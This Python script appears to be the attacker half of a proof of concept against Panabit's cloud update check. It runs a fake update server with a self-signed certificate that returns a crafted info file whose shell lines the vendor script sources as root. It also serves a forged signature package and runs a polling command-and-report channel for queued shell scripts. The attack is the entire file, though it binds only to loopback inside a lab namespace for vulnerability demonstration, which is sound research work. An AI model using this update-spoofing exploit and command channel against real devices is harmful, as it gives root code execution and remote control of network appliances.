#!/usr/bin/env python3
"""Attacker side of the B08-25 PoC: a fake Panabit update cloud + lab command channel.

usage: fake_cloud.py <lab_work_dir> <run_dir>
Start it INSIDE the isolated network namespace (ns_run.sh does); it binds loopback only.

 * HTTPS 127.0.0.1:9443, self-signed certificate (CN=download.panabit.com, no trusted chain)
     GET /api/DPI_<version>.info       -> attacker content; the vendor script sources this file
                                          (`. ${cloud_info}`, system_news_check:158)
     GET /json/index.php?r=package&action=download_package&file_md5=<md5>
                                       -> <lab_work_dir>/poc-dpi/dpi.pdb (attacker "signature DB" package)
     anything else                     -> 404 (the request is still logged)
 * HTTP  127.0.0.1:8000 lab command channel: the guest hook polls GET /cmd and POSTs /report.
   Commands are the oldest file in <run_dir>/queue/*.sh (moved to queue_done when served),
   outputs land in <run_dir>/reports/.
Every request is appended to <run_dir>/cloud.log.
"""
import hashlib
import http.server
import io
import os
import ssl
import subprocess
import sys
import tarfile
import threading
import time
from pathlib import Path

work, run = Path(sys.argv[1]).resolve(), Path(sys.argv[2]).resolve()
certs = work / 'certs'
certs.mkdir(exist_ok=True)
key, crt = certs / 'key.pem', certs / 'cert.pem'
if not key.exists():
    subprocess.run(['openssl', 'req', '-x509', '-newkey', 'rsa:2048', '-nodes', '-keyout', str(key),
                    '-out', str(crt), '-subj', '/CN=download.panabit.com', '-days', '3'],
                   check=True, capture_output=True)

MARK = '/tmp/poc_cloud_info_rce.txt'
# cloud_file_time must be > WEB_BUILD_TIME (epoch 1756288303, etc/panabit.inf) and cloud_dpi_md5 must
# differ from the md5 of the local dpi.so: both values come from this attacker-controlled file.
DPI_INFO = ('''cloud_file_time=4102444800
cloud_file_md5=pocdeadbeef00000000000000000000
cloud_dpi_md5=00000000000000000000000000000000
cloud_news_type=1
cloud_news_info="lab"
# ---- attacker-controlled content below; executed as root by `. ${cloud_info}` (system_news_check:158) ----
echo "$(date '+%F %T') sourced-cloud-info RCE: pid=$$ user=$(id -un) uid=$(id -u) cmdline=$(tr '\\0' ' ' </proc/$$/cmdline)" >> ''' + MARK + '''
id > /usr/panabit/poc_cloud_info_rce_persistent.txt
''').encode()

# attacker "DPI package": genuine dpi.so (so that the vendor loader accepts it), marker files
pdb = io.BytesIO()
pkgdir = work / 'poc-dpi' / 'panabitdb'
with tarfile.open(fileobj=pdb, mode='w:gz') as tf:
    for f in sorted(pkgdir.iterdir()):
        ti = tf.gettarinfo(str(f), arcname='panabitdb/' + f.name)
        ti.uid = ti.gid = 0
        ti.uname = ti.gname = 'root'
        ti.mtime = 1756286971
        with f.open('rb') as fh:
            tf.addfile(ti, fh)
PDB = pdb.getvalue()

queue, done, reports = run / 'queue', run / 'queue_done', run / 'reports'
for d in (queue, done, reports):
    d.mkdir(parents=True, exist_ok=True)
lock = threading.Lock()
logf = (run / 'cloud.log').open('ab', buffering=0)
conn_no = [0]


def log(line):
    logf.write((time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()) + ' ' + line + '\n').encode())


class Cloud(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'

    def log_message(self, fmt, *args):
        pass

    def _peer(self):
        with lock:
            conn_no[0] += 1
            n = conn_no[0]
        try:
            ver = self.connection.version()
            cipher = self.connection.cipher()[0]
        except Exception as e:  # plain HTTP channel
            ver, cipher = 'plain-http', '-'
        return f'conn#{n} {ver} {cipher}'

    def send(self, code, body, ctype='text/plain'):
        self.send_response(code)
        self.send_header('Content-Type', ctype)
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)
        return len(body)

    def do_GET(self):
        peer = self._peer()
        host = self.headers.get('Host', '-')
        path = self.path
        if path.startswith('/api/DPI_') and path.endswith('.info'):
            n = self.send(200, DPI_INFO)
            log(f'{peer} host={host} "GET {path}" -> 200 {n} bytes (attacker DPI info, self-signed cert accepted)')
        elif path.startswith('/json/index.php') and 'action=download_package' in path:
            n = self.send(200, PDB, 'application/gzip')
            log(f'{peer} host={host} "GET {path}" -> 200 {n} bytes dpi.pdb '
                f'sha256={hashlib.sha256(PDB).hexdigest()[:16]} (attacker package)')
        elif path == '/cmd':
            with lock:
                items = sorted(queue.glob('*.sh'))
                item = items[0] if items else None
                if item is not None:
                    data = item.read_bytes()
                    item.rename(done / item.name)
            if item is None:
                n = self.send(404, b'NO-CMD\n')
            else:
                n = self.send(200, data)
                log(f'lab-channel "GET /cmd" -> {item.name} ({n} bytes)')
        else:
            n = self.send(404, b'404 Not Found\n')
            log(f'{peer} host={host} "GET {path}" -> 404 {n} bytes')

    def do_POST(self):
        peer = self._peer()
        n = int(self.headers.get('Content-Length') or 0)
        body = self.rfile.read(n) if n else b''
        if self.path == '/report':
            name = time.strftime('%H%M%S') + f'_{os.getpid()}_{len(list(reports.iterdir())):03d}.txt'
            (reports / name).write_bytes(body)
            self.send(200, b'OK\n')
            log(f'lab-channel "POST /report" -> {name} ({len(body)} bytes)')
        else:
            self.send(404, b'404 Not Found\n')
            log(f'{peer} "POST {self.path}" -> 404')


def serve_https():
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.load_cert_chain(str(crt), str(key))
    srv = http.server.ThreadingHTTPServer(('127.0.0.1', 9443), Cloud)
    srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    srv.serve_forever()


def serve_http():
    srv = http.server.ThreadingHTTPServer(('127.0.0.1', 8000), Cloud)
    srv.serve_forever()


log(f'fake cloud start: cert sha256={hashlib.sha256(crt.read_bytes()).hexdigest()[:16]} '
    f'subject={subprocess.run(["openssl", "x509", "-noout", "-subject", "-in", str(crt)], capture_output=True, text=True).stdout.strip()}')
log(f'DPI info ({len(DPI_INFO)} bytes) md5={hashlib.md5(DPI_INFO).hexdigest()}; dpi.pdb {len(PDB)} bytes '
    f'md5={hashlib.md5(PDB).hexdigest()} entries=' + ','.join(p.name for p in sorted(pkgdir.iterdir())))
threading.Thread(target=serve_http, daemon=True).start()
threading.Thread(target=serve_https, daemon=True).start()
time.sleep(1)
print('READY fake cloud on 127.0.0.1:9443 (TLS, self-signed) and lab channel on 127.0.0.1:8000', flush=True)
while True:
    time.sleep(3600)
